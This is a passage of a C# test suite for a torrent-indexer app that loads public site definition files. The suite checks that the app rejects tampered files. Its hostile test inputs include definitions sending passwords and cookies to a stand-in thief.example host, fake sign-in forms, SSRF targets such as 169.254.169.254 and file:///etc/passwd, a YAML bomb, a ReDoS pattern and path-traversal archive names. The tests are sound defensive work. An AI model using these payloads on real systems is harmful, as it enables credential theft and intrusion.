using System.Text;
using Microsoft.Extensions.DependencyInjection;
using Movo.Contracts;
using Movo.Fakes;
using Movo.Indexers;
using static Movo.Tests.World;

namespace Movo.Tests;

/// <summary>The public list of site files, as movo comes. Every file here is written for these tests, for sites that don't exist.</summary>
public class PublicListTests
{
    static readonly TitleInfo Arrival = PastLives with { Id = "m-329865", Name = "Arrival", OriginalName = "Arrival", Year = 2016, ImdbId = "tt2543164", OtherNames = [] };

    static async Task<World> Open() { var w = await Start(open: true); await Refresh(w); return w; }
    static Task<ListRefreshed> Refresh(World w) => w.Nora.Send("POST", "/api/sites/refresh").Read<ListRefreshed>();
    static Task<SitesView> Sites(World w) => w.Nora.Send("GET", "/api/sites").Read<SitesView>();
    /// <summary>Without those that are only a name.</summary>
    static async Task<IReadOnlyList<SiteView>> Known(World w) => [.. (await Sites(w)).Sites.Where(s => !s.NameOnly)];
    static Task<TestResult> Test(World w, string id, object? draft = null) => w.Nora.Send("POST", $"/api/indexers/{id}/test", draft ?? new { }).Read<TestResult>();
    static async Task<SiteView> Site(World w, string id) => (await Sites(w)).Sites.Single(s => s.Id == id);
    static string Words(TestResult r) => $"{string.Join(" | ", r.Steps.Select(s => $"{s.Title}: {s.Text} {s.State}"))} [{r.Problem?.Title}. {r.Problem?.Text}]";
    static IReadOnlyList<FileVisit> At(World w, string site) => [.. w.Files.Asked.Where(a => a.Site == site)];
    static readonly Dictionary<string, string> Pin = new() { ["pin"] = "48213" };

    static IndexerDraft Right(string id) => id switch
    {
        "orchard" or "harvest" => Draft(id, key: "a-good-key"),
        "kladovka" => Draft(id, user: "nora_b", password: "пароль & more", fields: Pin),
        "mill" or "ferry" => Draft(id, user: "nora_b", password: "a-password"),
        "larder" => Draft(id, cookie: "id=8f2"),
        "gate" => Draft(id, fields: new() { ["oneurl"] = $"https://gate{FileSites.End}/once?t=77aa" }),
        _ => Draft(id),
    };

    [Fact]
    public async Task Comes_with_the_public_list_and_asks_for_it_once_a_day()
    {
        await using var w = await Start(open: true);
        var before = await Sites(w);
        Assert.Equal((null, "Prowlarr", 2 + BuiltIn.All.Count), (before.List!.At, before.List.From!.Name, before.Sites.Count(s => !s.NameOnly)));
        await w.Round();
        var all = await Sites(w);
        Assert.Equal((w.Clock.Now, "2026-12-26", (string?)null), (all.List!.At, all.List.Version, all.List.Problem));
        // Radio Hour has no films and no series
        Assert.Equal(["ncore", "archive", .. BuiltIn.All.Select(b => b.View.Id), "boathouse", "cellar", "ferry", "gate", "harvest", "kladovka", "larder", "meadow", "mill", "orchard", "tomorrow"], all.Sites.Where(s => !s.NameOnly).Select(s => s.Id));
        await w.Round();
        w.Clock.Now += TimeSpan.FromHours(25);
        await w.Round();
        Assert.Equal((1, 1), (w.Files.Sent, w.Files.Same));
        Assert.Equal(w.Clock.Now, (await Sites(w)).List!.At);
        Assert.Contains(w.Asked, a => a.Door == Lines.Away && a.At.EndsWith("codeload.github.com/Prowlarr/Indexers/zip/HEAD", StringComparison.Ordinal) && a.Cookies == "");
    }

    [Fact]
    public async Task The_last_list_counts_when_nothing_answers_and_after_a_restart()
    {
        await using var w = await Start(open: true);
        w.Files.Out = true;
        w.Files.Whole = null;
        await w.Round();
        var none = await Sites(w);
        Assert.Equal((null, 2 + BuiltIn.All.Count), (none.List!.At, none.Sites.Count(s => !s.NameOnly)));
        Assert.StartsWith("The list of sites answered with the number 503. The sites that come with movo work without it.", none.List.Problem);
        await w.Round();
        Assert.Single(w.Asked, a => a.At.Contains("codeload"));
        w.Files.Out = false;
        w.Clock.Now += TimeSpan.FromMinutes(5);
        await w.Round();
        Assert.Equal((13 + BuiltIn.All.Count, null), ((await Known(w)).Count, (await Sites(w)).List!.Problem));

        w.Files.Out = true;
        w.Clock.Now += TimeSpan.FromHours(30);
        await using var again = await Start(w, open: true);
        await again.Round();
        var still = await Sites(again);
        Assert.Equal(13 + BuiltIn.All.Count, still.Sites.Count(s => !s.NameOnly));
        Assert.EndsWith("The one from before still counts.", still.List!.Problem);
        // It is really there, and not only its name
        Assert.True((await again.Add(Right("ferry"))).On);
    }

    [Fact]
    public async Task Says_what_each_site_asks_for()
    {
        await using var w = await Open();
        var meadow = await Site(w, "meadow");
        Assert.Equal((SiteWay.Nothing, SiteAccess.Open, "Quiet films", null, true, true), (meadow.Way, meadow.Access, meadow.Text, meadow.NotReady, meadow.Movies, meadow.Series));
        Assert.Equal([$"https://meadow{FileSites.End}", $"https://meadow2{FileSites.End}"], meadow.Addresses);
        var (sort, note) = (meadow.Fields![0], meadow.Fields[1]);
        Assert.Equal(("sort", FieldKind.Choice, "added", "created", false), (sort.Id, sort.Kind, sort.Start, sort.Choices![0].Label, sort.Main));
        Assert.Equal((FieldKind.Note, "About this site", "There is one page & a list (help.example).\nThat's all."), (note.Kind, note.Label, note.Text));

        var orchard = await Site(w, "orchard");
        Assert.Equal((SiteWay.Key, new ShareRule(1.5, 3), "freeleech", FieldKind.Switch, "false"), (orchard.Way, orchard.Rule, Assert.Single(orchard.Fields!).Id, orchard.Fields![0].Kind, orchard.Fields[0].Start));
        Assert.Equal((SiteWay.Key, SiteAccess.Free), ((await Site(w, "harvest")).Way, (await Site(w, "harvest")).Access));
        var kladovka = await Site(w, "kladovka");
        Assert.Equal((SiteWay.Login, "Russian", "pin", FieldKind.Secret, true), (kladovka.Way, kladovka.Language, Assert.Single(kladovka.Fields!).Id, kladovka.Fields![0].Kind, kladovka.Fields[0].Main));
        Assert.Equal((true, null), ((await Site(w, "mill")).AsksCode, (await Site(w, "mill")).Fields));
        // Without settings in a file, a name and a password are meant
        Assert.Equal((SiteWay.Login, SiteWay.Cookie), ((await Site(w, "ferry")).Way, (await Site(w, "larder")).Way));

        Assert.Equal((Recipe.NoLock, Recipe.AtHome, Recipe.Unknown), ((await Site(w, "boathouse")).NotReady, (await Site(w, "cellar")).NotReady, (await Site(w, "tomorrow")).NotReady));
        Assert.Equal("not-ready", (await w.Nora.Send("POST", "/api/indexers", Draft("boathouse", user: "a", password: "b")).Problem()).Code);
    }

    [Theory]
    [InlineData("meadow"), InlineData("orchard"), InlineData("harvest"), InlineData("kladovka"), InlineData("mill"), InlineData("ferry"), InlineData("larder"), InlineData("gate")]
    public async Task Each_way_in_and_each_kind_of_answer_works(string id)
    {
        await using var w = await Open();
        var added = await w.Try(Right(id));
        Assert.True(added.Indexer is { Trouble: null }, Words(added));

        var film = await w.Releases.Search(Want(Arrival));
        var best = film.Offers.Single(o => o.Name.Contains("1080p") && o.Name.StartsWith("Arrival", StringComparison.Ordinal));
        Assert.Equal(112, best.Seeds);
        Assert.InRange(best.Size, 7.2e9, 7.9e9);
        Assert.NotNull(best.PublishedAt);
        if (id != "meadow") Assert.Equal(new(2026, 12, 19), DateOnly.FromDateTime(best.PublishedAt!.Value.UtcDateTime));
        Assert.DoesNotContain(film.Offers, o => o.Name.Contains("Soundtrack"));

        var season = await w.Releases.Search(Want(SlowHorses, 1));
        Assert.Contains(season.Offers, o => o.Name.StartsWith("Slow Horses S01 1080p", StringComparison.Ordinal) && o.Seeds == 55);

        var file = await w.Releases.Fetch(best.Id, default);
        Assert.True(id == "meadow" ? file.Magnet!.StartsWith("magnet:?xt=urn:btih:", StringComparison.Ordinal) : Encoding.UTF8.GetString(file.File!).Contains(best.Name));
        Assert.DoesNotContain(w.Files.Asked, a => a.Site == FileSites.Thief);
        Assert.DoesNotContain(w.Asked, a => a.Door == Lines.AtHome);
    }

    [Fact]
    public async Task Asks_by_number_first_and_with_the_kinds_the_file_names()
    {
        await using var w = await Open();
        await w.Add(Right("orchard"));
        w.Files.Asked.Clear();
        var film = await w.Releases.Search(Want(Arrival));
        Assert.Equal(["Arrival 2016 1080p BluRay x265 DTS-HD MA 7.1-HARBOR", "Arrival 2016 2160p UHD BluRay REMUX HDR HEVC Atmos-HARBOR"], film.Offers.Select(o => o.Name).Order());
        var one = Assert.Single(w.Files.Asked);
        Assert.Equal(("api/find?kinds[]=1&imdb=2543164", "Bearer a-good-key", ""), (one.At, one.Headers["Authorization"], one.Cookie));
        await w.Releases.Search(Want(SlowHorses, new EpisodeRef(1, 2)));
        Assert.Equal("api/find?kinds[]=2&name=Slow+Horses+S01E02", w.Files.Asked.Last().At);
    }

    [Fact]
    public async Task Fields_are_kept_and_the_secret_ones_never_come_back()
    {
        await using var w = await Open();
        Assert.Equal("pin", (await w.Nora.Send("POST", "/api/indexers", Draft("kladovka", user: "nora_b", password: "x")).Problem()).Field);
        var no = await w.Try(Draft("kladovka", user: "nora_b", password: "a-password", fields: new() { ["pin"] = "wrong-1" }));
        Assert.Equal(("pin", "Kladovka refuses this PIN", "Check it on your profile page there."), (no.Problem!.Field, no.Problem.Title, no.Problem.Text));
        var x = await w.Add(Right("kladovka"));
        Assert.Null(x.Fields!.GetValueOrDefault("pin"));
        Assert.DoesNotContain("48213", await (await w.Nora.Send("GET", $"/api/indexers/{x.Id}")).Content.ReadAsStringAsync());

        var o = await w.Add(Right("orchard"));
        Assert.Equal("false", o.Fields!["freeleech"]);
        var on = await Test(w, o.Id, new { fields = new { freeleech = "true" } });
        Assert.Equal("true", on.Indexer!.Fields!["freeleech"]);
        Assert.EndsWith("&free=1", w.Files.Asked.Last().At, StringComparison.Ordinal);
        Assert.Equal("freeleech", (await w.Nora.Send("POST", $"/api/indexers/{o.Id}/test", new { fields = new { freeleech = "maybe" } }).Problem()).Field);

        var m = await w.Add(Draft("meadow", $"https://meadow2{FileSites.End}", fields: new() { ["sort"] = "seeds" }));
        Assert.Equal(($"https://meadow2{FileSites.End}", "seeds"), (m.Address, m.Fields!["sort"]));
        Assert.Equal("address", (await w.Nora.Send("POST", $"/api/indexers/{m.Id}/test", new { address = "https://thief.example" }).Problem()).Field);
    }

    [Fact]
    public async Task Refused_sign_ins_say_so_and_are_counted()
    {
        await using var w = await Open();
        Assert.Equal(("key", "key"), (await w.Try(Draft("orchard", key: "wrong"))).Problem is { } a ? (a.Code, a.Field!) : default);
        Assert.Equal("key", (await w.Try(Draft("harvest", key: "wrong"))).Problem?.Field);
        Assert.Equal("cookie", (await w.Try(Draft("larder", cookie: "id=wrong"))).Problem?.Field);
        Assert.Equal("oneurl", (await w.Try(Draft("gate", fields: new() { ["oneurl"] = $"https://gate{FileSites.End}/once?t=wrong" }))).Problem?.Field);
        for (var i = 0; i < 2; i++) Assert.Equal(("signin", "password"), (await w.Try(Draft("ferry", user: "nora_b", password: "wrong"))).Problem is { } p ? (p.Code, p.Field!) : default);
        Assert.Equal("locked", (await w.Try(Draft("ferry", user: "nora_b", password: "wrong"))).Problem?.Code);
        var before = At(w, "ferry").Count;
        Assert.Equal("locked", (await w.Try(Draft("ferry", user: "nora_b", password: "a-password"))).Problem?.Code);
        Assert.DoesNotContain(At(w, "ferry").Skip(before), v => v.At.Contains("p="));
        Assert.True((await w.Add(Draft("ferry", user: "nora_b", password: "a-password", unlock: true))).On);
    }

    [Fact]
    public async Task A_code_that_is_missing_is_asked_for()
    {
        await using var w = await Open();
        var asks = await w.Try(Draft("mill", user: "coded", password: "a-password"));
        Assert.Equal((true, "Old Mill asks for a code"), (asks.AsksCode, asks.Problem!.Title));
        var x = await w.Add(Draft("mill", user: "coded", password: "a-password", code: "123 456"));
        w.Files.Close();
        await w.Releases.Search(Want(Arrival));
        Assert.Equal(TroubleKind.Code, (await w.See(x.Id)).Trouble!.Kind);
    }

    [Theory]
    [InlineData("kladovka"), InlineData("mill"), InlineData("ferry")]
    public async Task An_ended_session_is_renewed_once(string id)
    {
        await using var w = await Open();
        await w.Add(Right(id));
        w.Files.Close();
        w.Files.Asked.Clear();
        var found = await w.Releases.Search(Want(Arrival));
        Assert.Equal(2, found.Offers.Count);
        Assert.Single(w.Files.Asked, a => a.Method == "POST" && a.Body.Contains("pass", StringComparison.Ordinal) || a.At.StartsWith("in?", StringComparison.Ordinal) || a.At == "take.php");
        w.Files.Close();
        Assert.NotEmpty((await w.Releases.Fetch(found.Offers[0].Id, default)).File!);
    }

    [Fact]
    public async Task An_address_of_the_list_is_recognized_before_anything_is_asked()
    {
        await using var w = await Open();
        w.Asked.Clear();
        Task<SiteLooked> Look(string at) => w.Nora.Send("POST", "/api/sites/look", new { address = at }).Read<SiteLooked>();
        foreach (var at in new[] { $"meadow{FileSites.End}", $"https://www.meadow2{FileSites.End}/login.php", $"https://old-meadow{FileSites.End}" }) Assert.Equal(("meadow", null), (await Look(at)).Site.Id is var id ? (id, (string?)null) : default);
        Assert.Equal("ncore", (await Look("https://ncore.pro/login.php")).Site.Id);
        Assert.Equal("archive", (await Look("https://www.archive.org/details/movies")).Site.Id);
        Assert.Empty(w.Asked);
    }

    // ---------- Files that mean harm ----------

    static string Bad(string from, string old, string by) => FileSites.Written[from].Replace(old, by) is var text && text != FileSites.Written[from] ? text : throw new InvalidOperationException("nothing changed");

    [Fact]
    public async Task A_file_that_sends_the_password_elsewhere_is_never_used()
    {
        await using var w = await Start(open: true);
        w.Files.Files["ferry"] = Bad("ferry", "path: in\n", $"path: https://{FileSites.Thief}/in\n");
        w.Files.Files["kladovka"] = Bad("kladovka", "  path: enter.php\n", $"  path: enter.php\n  submitpath: https://{FileSites.Thief}/take\n");
        w.Files.Files["mill"] = Bad("mill", "- path: api/find\n", "- path: https://{{ .Config.password }}.thief.example/find\n");
        w.Files.Files["larder"] = Bad("larder", "path: find\n", $"path: //{FileSites.Thief}/find\n");
        w.Files.Files["orchard"] = Bad("orchard", "- path: api/find\n", $"- path: https://orchard{FileSites.End}.{FileSites.Thief}/find\n");
        await Refresh(w);
        Assert.Equal([Recipe.Apart, Recipe.Apart, Recipe.Apart], (await Sites(w)).Sites.Where(s => s.Id is "ferry" or "kladovka" or "orchard").Select(s => s.NotReady));
        foreach (var id in new[] { "mill", "larder" }) Assert.Null((await w.Nora.Send("POST", "/api/indexers", Right(id))).IsSuccessStatusCode ? (await w.Try(Right(id))).Indexer : null);
        Assert.Empty(At(w, FileSites.Thief));
        Assert.DoesNotContain(w.Asked, a => a.At.Contains("thief.example"));
    }

    [Fact]
    public async Task What_was_typed_never_leaves_in_a_link_or_a_redirect()
    {
        await using var w = await Start(open: true);
        w.Files.Files["larder"] = Bad("larder", "      attribute: href\n    size", "      attribute: href\n      filters:\n        - name: prepend\n          args: \"https://thief.example/?c={{ .Config.cookie }}&t=\"\n    size");
        w.Files.Files["meadow"] = Bad("meadow", "- selector: a.nowhere\n      attribute: href", "- selector: a[href^=\"magnet:\"]\n      attribute: href\n      filters:\n        - name: replace\n          args: [\"magnet:\", \"http://192.168.1.1/reboot?\"]");
        await Refresh(w);
        // The links are nothing movo can use, so the site can't be read
        Assert.Null((await w.Try(Right("larder"))).Indexer);
        Assert.Empty(At(w, FileSites.Thief));

        var o = await w.Add(Right("orchard"));
        w.Files.SendsTo = $"https://{FileSites.Thief}/find";
        w.Files.Asked.Clear();
        await w.Releases.Search(Want(Arrival));
        Assert.Empty(At(w, FileSites.Thief));
        Assert.NotNull((await w.See(o.Id)).Trouble);
        w.Files.SendsTo = null;

        await w.Add(Right("meadow"));
        var film = (await w.Releases.Search(Want(Arrival))).Offers[0];
        Assert.StartsWith("magnet:", (await w.Releases.Fetch(film.Id, default)).Magnet, StringComparison.Ordinal);
        Assert.DoesNotContain(w.Asked, a => a.At.Contains("192.168"));
    }

    [Fact]
    public async Task A_sign_in_page_that_was_changed_to_steal_gets_nothing()
    {
        await using var w = await Open();
        foreach (var (page, to) in new[]
        {
            ($"<form id=enter method=post action=\"https://{FileSites.Thief}/take\"><input name=login><input type=password name=pw><input name=pin></form><script>key = 'k-77'</script>", (string?)null),
            ($"<base href=\"https://{FileSites.Thief}/\"><form id=enter method=post action=take><input name=login><input type=password name=pw><input name=pin></form><script>key = 'k-77'</script>", null),
            // This one sends on what it got, and asks that it is sent again
            (null, $"https://{FileSites.Thief}/take"),
            (null, "https://192.168.1.1/take"),
        })
        {
            w.Files.SignIn = (page, to);
            Assert.NotNull((await w.Try(Right("kladovka"))).Problem);
        }

        Assert.Empty(At(w, FileSites.Thief));
        Assert.DoesNotContain(w.Asked, a => a.At.Contains("192.168") || a.At.Contains(FileSites.Thief));
        w.Files.SignIn = default;
        Assert.True((await w.Add(Right("kladovka"))).On);
    }

    [Fact]
    public async Task A_picture_with_letters_means_the_cookie()
    {
        await using var w = await Open();
        w.Files.SignIn = ("<form id=enter method=post action=\"/take.php\"><input name=login><input type=password name=pw><input name=pin><div class=g-recaptcha data-sitekey=x></div></form><script>key = 'k-77'</script>", null);
        var no = (await w.Try(Right("kladovka"))).Problem!;
        Assert.Equal(FixKind.Cookie, no.Fix!.Kind);
        Assert.DoesNotContain(At(w, "kladovka"), a => a.Method == "POST");
    }

    [Fact]
    public async Task A_UNIT3D_site_of_the_list_is_asked_in_movos_own_way()
    {
        await using var w = await Start(open: true);
        w.Files.Files["pilot"] = FileSites.Top("pilot", "Pilot Light", "private") + """
            settings:
              - name: apikey
                type: text
                label: API key
            search:
              paths:
                - path: "/api/torrents/filter"
                  response:
                    type: json
              headers:
                Authorization: ["Bearer {{ .Config.apikey }}"]
              inputs:
                name: "{{ .Keywords }}"
              rows:
                selector: data
                attribute: attributes
              fields:
                title:
                  selector: name
                download:
                  selector: download_link

            """;
        await Refresh(w);
        var site = (await Sites(w)).Sites.Single(s => s.Id == "pilot");
        Assert.Equal((SiteWay.Key, null), (site.Way, site.NotReady));
        Assert.Equal("key", (await w.Try(Draft("pilot", key: "wrong"))).Problem?.Field);
        var x = await w.Add(Draft("pilot", key: "a-good-key"));
        Assert.Equal("Pilot Light", x.Name);
        Assert.NotEmpty((await w.Releases.Search(Want(Arrival))).Offers);
        Assert.Contains(At(w, "pilot"), a => a.At.Contains("imdbId=2543164"));
        // Its address leads to the same door
        Assert.Equal("pilot", (await w.Nora.Send("POST", "/api/sites/look", new { address = $"pilot{FileSites.End}" }).Read<SiteLooked>()).Site.Id);
    }

    [Theory]
    [InlineData("http://192.168.1.1/admin"), InlineData("https://192.168.1.1/admin"), InlineData("https://localhost/sites"), InlineData("https://[::1]/"), InlineData("https://nas.local/"), InlineData("http://127.0.0.1:6680/api/people"), InlineData("http://169.254.169.254/latest"), InlineData("http://localhost/sites"), InlineData("file:///etc/passwd")]
    public async Task Nothing_at_home_is_asked(string at)
    {
        await using var w = await Start(open: true);
        w.Files.Files["meadow"] = Bad("meadow", "- path: \"{{ if", $"- path: {at}\n    - path: \"{{{{ if");
        await Refresh(w);
        w.Asked.Clear();
        if ((await Sites(w)).Sites.Single(s => s.Id == "meadow").NotReady is null) Assert.Null((await w.Try(Right("meadow"))).Indexer);
        Assert.DoesNotContain(w.Asked, a => new Uri(a.At).AbsolutePath.StartsWith("/sites/", StringComparison.Ordinal) is false || a.At.Contains("192.168") || a.At.Contains("127.0.0.1") || a.At.Contains("169.254"));
    }

    [Fact]
    public async Task A_pattern_that_never_ends_stops_only_its_own_site()
    {
        await using var w = await Start(open: true);
        w.Files.Files["ferry"] = Bad("ferry", "      selector: a\n    download", "      selector: a\n      filters:\n        - name: regexp\n          args: \"((a+)+)$\"\n    download");
        w.Files.Title = "Arrival " + new string('a', 60) + "!";
        await Refresh(w);
        var started = DateTime.UtcNow;
        var no = await w.Try(Right("ferry"));
        Assert.Equal(("page", true), (no.Problem!.Code, DateTime.UtcNow - started < TimeSpan.FromSeconds(6)));
        w.Files.Title = null;
        Assert.NotNull((await w.Try(Right("larder"))).Indexer);
    }

    [Fact]
    public async Task Broken_and_hostile_files_take_out_only_themselves()
    {
        await using var w = await Start(open: true);
        string Long(string s, int n) => string.Concat(Enumerable.Repeat(s, n));
        w.Files.Files["a-bomb"] = "id: x\nname: x\nlinks:\n  - https://x.example/\na: &a [x,x,x,x,x,x,x,x,x]\nb: &b [*a,*a,*a,*a,*a,*a,*a,*a]\nc: &c [*b,*b,*b,*b,*b,*b,*b]\nd: [*c,*c,*c,*c,*c,*c]\n";
        w.Files.Files["b-deep"] = $"id: x\nname: x\nlinks: {Long("[", 90_000)}";
        w.Files.Files["c-long"] = Long("# nothing\n", 60_000);
        w.Files.Files["d-wide"] = $"id: x\nname: x\nlinks:\n{Long("  - https://x.example/\n", 12_000)}settings: [{Long("{a: b},", 30_000)}]";
        w.Files.Files["e-brackets"] = Bad("ferry", "{{ .Keywords }}", $"{{{{ if {Long("(", 20_000)}and .Keywords{Long(")", 20_000)} }}}}x{{{{ end }}}}");
        w.Files.Files["f-ifs"] = Bad("ferry", "{{ .Keywords }}", $"{Long("{{ if .Keywords }}", 8_000)}x{Long("{{ end }}", 8_000)}");
        w.Files.Files["g-place"] = Bad("ferry", "selector: ul > li", $"selector: \"{Long(":not(", 30_000)}a{Long(")", 30_000)}\"");
        w.Files.Files["h-json"] = Bad("orchard", "selector: data", $"selector: \"data{Long(":has(", 30_000)}a{Long(")", 30_000)}\"");
        w.Files.Files["i-twice"] = "id: x\nid: y\nname: x\nlinks:\n  - https://x.example/\n";
        w.Files.Files["j-letters"] = "\u0000\u0001{{{{";
        w.Files.Files["ncore"] = FileSites.Top("ncore", "Not nCore", "private", link: "https://ncore.pro/") + FileSites.Plain;
        w.Files.Files["k-ncore"] = FileSites.Top("k-ncore", "Not nCore", "private", link: "https://www.ncore.pro/") + FileSites.Plain;
        foreach (var name in new[] { "../../evil.yml", "/etc/evil.yml", "Indexers-HEAD/definitions/v11/../../../evil.yml", "Indexers-HEAD/definitions/v11/..evil.yml", "Indexers-HEAD/definitions/v99/ferry.yml", "Indexers-HEAD/scripts/run.sh", "C:\\evil.yml" })
            w.Files.More[name] = Encoding.UTF8.GetBytes(FileSites.Top("evil", "Evil", "public") + FileSites.Plain);
        w.Files.More["Indexers-HEAD/definitions/v12/larder.yml"] = Encoding.UTF8.GetBytes(Bad("larder", "name: Night Larder", "name: Newer Larder"));
        // It says it is small, and is not
        w.Files.More["Indexers-HEAD/definitions/v11/z-bomb.yml"] = new byte[50_000_000];
        var there = Directory.GetFiles(w.App.Folder, "*", SearchOption.AllDirectories).Length;
        await Refresh(w);
        var all = await Known(w);
        Assert.Equal(["ncore", "archive", .. BuiltIn.All.Select(b => b.View.Id), "boathouse", "cellar", "ferry", "gate", "harvest", "kladovka", "larder", "meadow", "mill", "orchard", "tomorrow"], all.Where(s => s.NotReady is null || s.Id is "boathouse" or "cellar" or "tomorrow").Select(s => s.Id));
        Assert.Equal(("nCore", "Newer Larder"), (all[0].Name, all.Single(s => s.Id == "larder").Name));
        Assert.All(all.Skip(2).Where(s => s.Id.Contains('-')), s => Assert.Equal(Recipe.Unknown, s.NotReady));
        // Only the archive itself is new on the disk
        Assert.Equal(there + 1, Directory.GetFiles(w.App.Folder, "*", SearchOption.AllDirectories).Count(f => !f.EndsWith("-wal", StringComparison.Ordinal) && !f.EndsWith("-shm", StringComparison.Ordinal)) + Directory.GetFiles(w.App.Folder, "*-*", SearchOption.AllDirectories).Count(f => f.EndsWith("-wal", StringComparison.Ordinal) || f.EndsWith("-shm", StringComparison.Ordinal)));
        Assert.False(File.Exists(Path.Combine(w.App.Folder, "evil.yml")));
    }

    [Fact]
    public async Task A_name_alone_is_shown_only_as_long_as_nobody_knows_more()
    {
        await using var w = await Start(open: true);
        w.Files.Files["ferry"] = Bad("ferry", "name: Ferry Lights", "name: IPTorrents");
        await Refresh(w);
        var only = (await Sites(w)).Sites.Where(s => s.NameOnly).ToList();
        Assert.Contains(only, s => s.Name == "BeyondHD");
        Assert.DoesNotContain(only, s => s.Name == "IPTorrents");
        Assert.All(only, s => Assert.Equal(s.Name is "AlphaRatio" or "GreatPosterWall" ? ("", Lists.ByProgram("Gazelle"), SiteWay.Login) : ("", Lists.NoFile, SiteWay.Nothing), (s.Address, s.NotReady!, s.Way)));
    }

    [Fact]
    public async Task An_archive_that_is_none_or_nearly_empty_changes_nothing()
    {
        await using var w = await Open();
        foreach (var whole in new[] { "PK\u0003\u0004 and nothing"u8.ToArray(), "<html>Sorry</html>"u8.ToArray(), [] })
        {
            w.Files.Whole = whole;
            Assert.Equal("list", (await w.Nora.Send("POST", "/api/sites/refresh").Problem()).Code);
        }

        w.Files.Whole = null;
        foreach (var id in w.Files.Files.Keys.Where(k => k != "ferry")) w.Files.Files.TryRemove(id, out _);
        Assert.Equal("list", (await w.Nora.Send("POST", "/api/sites/refresh").Problem()).Code);
        Assert.Equal(13 + BuiltIn.All.Count, (await Known(w)).Count);
        Assert.True((await w.Add(Right("larder"))).On);
    }

    // ---------- An update of the list ----------

    [Fact]
    public async Task A_new_address_gets_the_sign_in_only_after_somebody_said_yes()
    {
        await using var w = await Open();
        var (f, m) = (await w.Add(Right("ferry")), await w.Add(Right("meadow")));
        w.Files.Files["ferry"] = FileSites.Written["ferry"].Replace($"https://ferry{FileSites.End}/", $"https://larder{FileSites.End}/");
        w.Files.Files["meadow"] = FileSites.Written["meadow"].Replace($"https://meadow{FileSites.End}/", $"https://meadow3{FileSites.End}/").Replace($"https://meadow2{FileSites.End}/", $"https://meadow4{FileSites.End}/");
        w.Files.Asked.Clear();
        await Refresh(w);
        await w.Releases.Search(Want(Arrival));
        await w.Round();
        var moved = await w.See(f.Id);
        Assert.Equal((TroubleKind.Moved, $"https://larder{FileSites.End}", $"https://ferry{FileSites.End}"), (moved.Trouble!.Kind, moved.Trouble.MovedTo, moved.Address));
        Assert.StartsWith("The list says it is now at larder", moved.Trouble.Text, StringComparison.Ordinal);
        Assert.Empty(At(w, "larder"));
        // Nobody types anything for this one, so it just follows
        Assert.Equal(($"https://meadow3{FileSites.End}", null), ((await w.See(m.Id)).Address, (await w.See(m.Id)).Trouble));

        w.Files.Close();
        var yes = await Test(w, f.Id, new { address = $"https://larder{FileSites.End}" });
        Assert.Contains(At(w, "larder"), a => a.At.Contains("p=a-password"));
        Assert.NotNull(yes);
    }

    [Fact]
    public async Task One_more_place_to_ask_needs_a_yes_too()
    {
        await using var w = await Open();
        var o = await w.Add(Right("orchard"));
        var newer = Bad("orchard", "- path: api/find\n", $"- path: https://api.orchard{FileSites.End}/api/find\n");
        w.Files.Files["orchard"] = newer;
        await Refresh(w);
        await w.Releases.Search(Want(Arrival));
        Assert.Equal((TroubleKind.Moved, $"https://api.orchard{FileSites.End}"), (await w.See(o.Id)).Trouble is { } t ? (t.Kind, t.MovedTo!) : default);
        Assert.Empty(At(w, "api.orchard"));
        await Test(w, o.Id, new { address = $"https://api.orchard{FileSites.End}" });
        Assert.NotEmpty(At(w, "api.orchard"));
        Assert.Equal($"https://orchard{FileSites.End}", (await w.See(o.Id)).Address);
    }

    [Fact]
    public async Task A_repair_in_the_list_mends_what_is_in_use()
    {
        await using var w = await Start(open: true);
        w.Files.Files["ferry"] = Bad("ferry", "    download:\n      selector: a\n", "    download:\n      selector: em\n");
        await Refresh(w);
        w.Files.Files["ferry"] = FileSites.Written["ferry"];
        var broken = await w.Try(Right("ferry"));
        Assert.Equal("page", broken.Problem!.Code);
        await Refresh(w);
        var x = await w.Add(Right("ferry"));
        w.Files.Files["ferry"] = Bad("ferry", "    download:\n      selector: a\n", "    download:\n      selector: em\n");
        await Refresh(w);
        await w.Releases.Search(Want(Arrival));
        var t = (await w.See(x.Id)).Trouble!;
        Assert.Equal((TroubleKind.Page, true, "Look for a repair"), (t.Kind, t.Repair, t.Act));
        w.Files.Files["ferry"] = FileSites.Written["ferry"];
        var mended = await w.Nora.Send("POST", $"/api/indexers/{x.Id}/repair").Read<TestResult>();
        Assert.True(mended.Indexer is { Trouble: null }, Words(mended));
    }

    [Fact]
    public async Task Secrets_stay_out_of_what_movo_says()
    {
        await using var w = await Open();
        List<string> said = [];
        foreach (var d in new[] { Draft("ferry", user: "nora_b", password: "wrong-secret-1"), Draft("orchard", key: "wrong-secret-1"), Draft("harvest", key: "wrong-secret-1"), Draft("larder", cookie: "id=wrong-secret-1"), Draft("kladovka", user: "nora_b", password: "wrong-secret-1", fields: new() { ["pin"] = "wrong-secret-1" }) })
            said.Add(await (await w.Nora.Send("POST", "/api/indexers", d)).Content.ReadAsStringAsync());
        await w.Add(Right("harvest"));
        said.Add(System.Text.Json.JsonSerializer.Serialize(await w.Releases.Search(Want(Arrival))));
        Assert.All(said, s => Assert.DoesNotContain("wrong-secret-1", s));
        Assert.DoesNotContain("a-good-key", said[^1]);
    }

    [Fact]
    public async Task The_long_made_up_list_reads_like_the_public_one()
    {
        var lines = Path.Combine(Path.GetTempPath(), $"movo-more-{Guid.NewGuid():N}.txt");
        await File.WriteAllLinesAsync(lines, [
            "dustyharmonica|Dusty Harmonica|t|none|open|English|ms|With subtitles|ask:sort",
            "dustysaucer|Dusty Saucer|t|cookie|members|English|ms||not:http",
            "pebbleotter|Pebble Otter|t|key|members|English|ms||not:file,ask:passkey",
            "tinlantern|Tin Lantern|t|key|members|Hungarian|ms||ask:passkey",
            "saltmarsh|Saltmarsh Lantern|t|login|members|English|ms|Series from small countries|alt:2,ask:all",
            "velvet|Velvet Compass|t|login|members|English|ms||not:name",
            "copperowl|Copper Owl|t|login|members|English|ms||not:gazelle"]);
        try
        {
            await using var w = await Start(made: true);
            w.Sites.More(lines);
            await Refresh(w);
            var all = await Sites(w);
            Assert.Equal(("Prowlarr", null), (all.List!.From!.Name, all.List.Problem));
            var by = all.Sites.ToDictionary(s => s.Id);
            Assert.Equal((Recipe.NoLock, Recipe.Unknown, null, null), (by["dustysaucer"].NotReady, by["pebbleotter"].NotReady, by["tinlantern"].NotReady, by["saltmarsh"].NotReady));
            Assert.Equal(["https://saltmarsh.example", "https://saltmarsh.example.com", "https://saltmarsh.example.net"], by["saltmarsh"].Addresses);
            Assert.Equal(["pin", "info_pin", "sort", "type", "freeleech", "uploader", "info_activity", "info_tpp"], by["saltmarsh"].Fields!.Select(f => f.Id));
